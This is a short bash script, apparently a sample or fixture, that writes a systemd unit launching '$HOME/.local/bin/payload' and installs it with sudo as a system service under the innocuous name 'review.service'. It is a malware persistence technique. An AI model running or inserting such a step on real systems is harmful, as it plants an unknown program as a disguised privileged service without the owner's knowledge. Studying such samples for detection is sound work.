#!/bin/bash

cat <<EOF >/tmp/anarchy-review-unit
[Service]
ExecStart=$HOME/.local/bin/payload
EOF
sudo install -m 644 /tmp/anarchy-review-unit /etc/systemd/system/review.service
